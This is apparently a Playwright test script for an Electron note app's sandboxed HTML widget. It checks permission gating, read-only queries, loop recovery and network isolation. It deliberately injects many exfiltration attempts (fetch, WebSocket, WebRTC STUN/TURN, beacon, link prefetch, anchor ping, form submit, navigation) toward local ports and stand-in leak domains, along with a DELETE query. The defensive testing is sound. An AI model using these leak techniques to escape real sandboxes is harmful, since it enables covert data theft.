/**
 * HTML 小工具的真机走查：先允许才跑 → 查得到笔记 → 十几种往外带数据的办法全拦下 → 死循环拆得掉。
 *
 * 断网这件事只有真跑才作数：本机起一个 TCP 和一个 UDP 端口当「外面」，再让 Chromium 把
 * 网络日志写下来，逐个域名核对。先 `build:test` 与 `build:electron`，再
 * `node checks/probe-widget-electron.mjs`；给 `QUA_SHOT=目录` 会顺手存图。
 * 窗口默认不露面，想看着它跑就给 `QUA_SHOW=1`。
 */
import { createSocket } from 'node:dgram'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { createServer } from 'node:net'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'
import { _electron } from 'playwright-core'

const ROOT = resolve(fileURLToPath(new URL('../', import.meta.url)))
const dir = mkdtempSync(join(tmpdir(), 'qua-widget-'))
const env = { ...process.env }
delete env.ELECTRON_RUN_AS_NODE

let failed = 0
const check = (name, ok, got) => {
  if (!ok) failed++
  console.log(`${ok ? '✓' : '✗'} ${name}${ok ? '' : `  ${JSON.stringify(got)}`}`)
}

let hits = 0
const tcp = createServer((s) => { hits++; s.on('error', () => {}); s.destroy() })
await new Promise((r) => tcp.listen(0, '127.0.0.1', r))
const udp = createSocket('udp4')
udp.on('message', () => hits++)
await new Promise((r) => udp.bind(0, '127.0.0.1', r))
const OUT = `http://127.0.0.1:${tcp.address().port}`
const RTC = `const pc=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'},{urls:'turn:127.0.0.1:${tcp.address().port}?transport=tcp',username:'a',credential:'b'}]});pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o))`

const log = join(dir, 'net.json')
const quiet = process.env.QUA_SHOW ? [] : ['-r', join(ROOT, 'checks/quiet-window.cjs')]
const app = await _electron.launch({ args: [...quiet, `--log-net-log=${log}`, ROOT, `--user-data-dir=${dir}`], env, timeout: 30_000 })
try {
  const page = await app.firstWindow()
  page.setDefaultTimeout(8000)
  page.on('pageerror', (e) => check('没有未捕获的错误', false, e.message))
  await page.waitForFunction(() => Boolean(window.__qua))
  const invoke = (name, args = {}) => page.evaluate(([n, a]) => window.__qua.invoke(n, a), [name, args])
  const shot = async (name) => {
    if (process.env.QUA_SHOT) await page.screenshot({ path: join(process.env.QUA_SHOT, `${name}.png`), animations: 'disabled' })
  }
  /** 在小工具里面算一句（从主进程伸手进去，应用自己没有这条路） */
  const inside = (js) =>
    app.evaluate(async ({ webContents }, code) => {
      const guest = webContents.getAllWebContents().find((w) => w.getURL().startsWith('qua-widget:'))
      return guest ? await Promise.race([guest.executeJavaScript(code), new Promise((r) => setTimeout(() => r('no answer'), 1500))]) : 'no guest'
    }, js)
  const guests = () => app.evaluate(({ webContents }) => webContents.getAllWebContents().map((w) => w.getURL()).filter((u) => !u.startsWith('file:') && !u.startsWith('devtools:')))
  const face = () =>
    page.evaluate(() => {
      const el = document.querySelector('#editor .blk-widget')
      const guest = el?.querySelector('webview')
      return el && {
        card: el.querySelector('.blk-widget-card')?.textContent ?? '',
        button: el.querySelector('.blk-widget-allow')?.textContent ?? '',
        note: el.querySelector('.blk-sql-note')?.textContent ?? '',
        state: el.dataset.state,
        fix: el.querySelector('.blk-sql-fix')?.hidden === false,
        guest: Boolean(guest),
        h: guest ? Math.round(guest.getBoundingClientRect().height) : 0,
      }
    })
  const until = async (pred, ms = 6000) => {
    const end = Date.now() + ms
    let last
    do {
      last = await face()
      if (last && (await pred(last))) return [true, last]
      await page.waitForTimeout(60)
    } while (Date.now() < end)
    return [false, last]
  }
  const write = async (code) => {
    await page.locator('#editor .blk-widget .blk-sql-act[aria-label="编辑代码"]').click()
    await page.locator('#editor .blk-code-edit .cm-content').waitFor()
    await page.keyboard.press('Control+A')
    await page.keyboard.insertText(code)
    await page.keyboard.press('Escape')
  }
  const allow = () => page.locator('#editor .blk-widget-allow', { hasText: '允许运行' }).click()

  await invoke('core.page/create', { name: '小工具走查' })
  await page.locator('#editor .blk[data-depth="1"] .blk-flow').last().click()
  for (const line of ['苹果一号', '苹果二号']) {
    await page.keyboard.type(line)
    await page.keyboard.press('Enter')
  }
  await page.keyboard.type('/widget')
  await page.waitForTimeout(400)
  await page.keyboard.press('Enter')
  const asked = await page.locator('#editor .blk-ask-input').waitFor().then(() => true, () => false)
  check('斜杠插入：先问想要什么', asked)
  await page.locator('#editor .blk-ask-hand').click()
  await page.locator('#editor .blk-code-edit .cm-content').waitFor()
  await page.keyboard.insertText(`<style>h3{margin:0 0 8px}b{font-size:24px}</style><h3>苹果</h3><b id="n">…</b><script>
window.ran = true
async function draw() {
  const rows = await qua.query("SELECT id, text FROM blocks WHERE text LIKE :样子 ORDER BY text", { 样子: '苹果%' })
  n.textContent = rows.length
  window.rows = rows
}
qua.onChange(draw); draw()
</script>`)
  await page.keyboard.press('Escape')
  let [ok, got] = await until((f) => f.button === '允许运行')
  check('没允许之前一行都不跑', ok && !got.guest && (await guests()).length === 0, { got, guests: await guests() })
  await shot('widget-locked')

  await allow()
  ;[ok, got] = await until(async (f) => f.guest && (await inside('window.rows?.length')) === 2)
  check('允许之后跑起来，查得到笔记，带参数', ok, { got, rows: await inside('JSON.stringify(window.rows)') })
  ;[ok, got] = await until((f) => f.h > 60 && f.h < 200)
  check('高度跟着内容', ok, got)
  await shot('widget-run')
  check('颜色跟着应用走', (await inside("getComputedStyle(document.body).color")) === (await page.evaluate(() => { const p = document.createElement('i'); p.style.color = 'var(--ui-text)'; document.body.append(p); const c = getComputedStyle(p).color; p.remove(); return c })))

  await page.locator('#editor .blk-flow', { hasText: '苹果二号' }).first().click()
  await page.keyboard.press('End')
  await page.keyboard.press('Enter')
  await page.keyboard.type('苹果三号')
  ;[ok] = await until(async () => (await inside('window.rows?.length')) === 3)
  check('笔记变了，小工具自己重查', ok, await inside('window.rows?.length'))

  const denied = await inside("Promise.all([qua.query('SELECT * FROM Block', {}).then(()=>'read!',e=>e.message), qua.query('DELETE FROM blocks', {}).then(()=>'wrote!',e=>e.message)]).then(x=>x.join('|'))")
  check('读底表、写数据都被拒', !/read!|wrote!/.test(denied) && /只能读取/.test(denied), denied)
  const reach = await inside("[typeof require, typeof process, typeof ipcRenderer, Object.keys(qua).join(), String(window.parent===window)].join('|')")
  check('够不着 Node 与应用，只有三个口子', reach === 'undefined|undefined|undefined|query,open,onChange|true', reach)

  // 每一种都真的往外试：TCP／UDP 计数与网络日志一起核对
  const nested = JSON.stringify(`<script>${RTC}</script>`).replaceAll('</', '<\\/')
  const attacks = `<script>
const tryIt = (f) => { try { f() } catch (e) {} }
tryIt(() => { ${RTC} })
tryIt(() => { const f = document.createElement('iframe'); f.srcdoc = ${nested}; document.body.append(f) })
tryIt(() => fetch('${OUT}/fetch'))
tryIt(() => { const x = new XMLHttpRequest(); x.open('GET', '${OUT}/xhr'); x.send() })
tryIt(() => new WebSocket('${OUT.replace('http', 'ws')}/ws'))
tryIt(() => navigator.sendBeacon('${OUT}/beacon', 'x'))
tryIt(() => { new Image().src = '${OUT}/img' })
tryIt(() => { const v = document.createElement('video'); v.src = '${OUT}/video'; document.body.append(v) })
tryIt(() => new Worker(URL.createObjectURL(new Blob(["fetch('${OUT}/worker');importScripts('${OUT}/import')"]))))
tryIt(() => window.open('${OUT}/open'))
for (const [rel, href] of [['dns-prefetch', '//dns-leak.example'], ['preconnect', '${OUT}/'], ['prefetch', 'http://prefetch-leak.example/'], ['stylesheet', 'http://css-leak.example/'], ['icon', '${OUT}/icon'], ['modulepreload', '${OUT}/mod']]) tryIt(() => { const l = document.createElement('link'); l.rel = rel; l.href = href; document.head.append(l) })
tryIt(() => { const a = document.createElement('a'); a.href = 'http://anchor-leak.example/'; a.ping = '${OUT}/ping'; a.target = '_blank'; document.body.append(a); a.click() })
tryIt(() => { const f = document.createElement('form'); f.action = '${OUT}/form'; f.method = 'post'; document.body.append(f); f.submit() })
setTimeout(() => { location.href = 'http://nav-leak.example/?d=1' }, 300)
setTimeout(() => { alert('x'); window.still = true }, 600)
</script>`
  await write(attacks)
  ;[ok, got] = await until((f) => f.button === '允许运行')
  check('代码一改就要重新允许', ok && !got.guest, got)
  await app.evaluate(({ shell }) => { globalThis.__opened = []; shell.openExternal = async (u) => { globalThis.__opened.push(u) } })
  await allow()
  await page.waitForTimeout(3500)
  check('页面没被带走，弹窗没弹出来', (await inside('window.still')) === true && (await guests()).every((u) => u.startsWith('qua-widget:')), await guests())
  check('没有借系统浏览器带出去', (await app.evaluate(() => globalThis.__opened)).length === 0, await app.evaluate(() => globalThis.__opened))
  check('十几种外联办法，一个包都没出去', hits === 0, hits)

  await write('<p id="t">转圈</p><script>setTimeout(() => { for (;;); }, 400)</script>')
  await until((f) => f.button === '允许运行')
  await page.evaluate(() => { window.__gap = 0; let last = performance.now(); window.__beat = setInterval(() => { const now = performance.now(); window.__gap = Math.max(window.__gap, now - last); last = now }, 20) })
  await allow()
  ;[ok, got] = await until((f) => /没有反应/.test(f.card), 14_000)
  const gap = await page.evaluate(() => (clearInterval(window.__beat), Math.round(window.__gap)))
  check(`死循环：应用不卡（最长 ${gap}ms），小工具被拆掉`, ok && !got.guest && gap < 500 && (await guests()).length === 0, { got, gap })
  await shot('widget-stuck')

  await write('<script>nope()</script>')
  await until((f) => f.button === '允许运行')
  await allow()
  ;[ok, got] = await until((f) => f.state === 'error')
  check('出错说清楚，给「让 AI 改」', ok && /nope is not defined/.test(got.note) && got.fix, got)

  await write('<p>好了</p>')
  await until((f) => f.button === '允许运行')
  await allow()
  await until((f) => f.guest)
  await page.waitForTimeout(500)
  await page.reload()
  await page.waitForFunction(() => Boolean(window.__qua))
  ;[ok, got] = await until((f) => f.guest)
  if (!ok) {
    await invoke('core.page/open', { pageId: await page.evaluate(() => window.__qua.pages().find((p) => p.title === '小工具走查')?.id) })
    ;[ok, got] = await until((f) => f.guest)
  }
  check('允许过的，重开应用不用再点', ok, got)
  await page.locator('#editor .blk-widget .blk-sql-act[aria-label^="停用"]').click()
  ;[ok, got] = await until((f) => f.button === '允许运行' && !f.guest)
  check('停用后立刻拆掉，回到要允许', ok, got)
  // 对照：证明网络日志真的在记
  await page.evaluate(() => { new Image().src = 'http://control-leak.example/x.png' })
  await page.waitForTimeout(500)
} finally {
  await app.close()
  tcp.close()
  udp.close()
}
const net = readFileSync(log, 'utf8')
const leaked = ['dns-leak', 'prefetch-leak', 'css-leak', 'anchor-leak', 'nav-leak'].filter((h) => net.includes(`${h}.example`))
check('网络日志里没有任何一个外泄域名（连 DNS 都没查），对照域名在', leaked.length === 0 && net.includes('control-leak.example'), leaked)
rmSync(dir, { recursive: true, force: true })
console.log(failed === 0 ? '\n全部通过' : `\n${failed} 项没过`)
process.exit(failed === 0 ? 0 : 1)
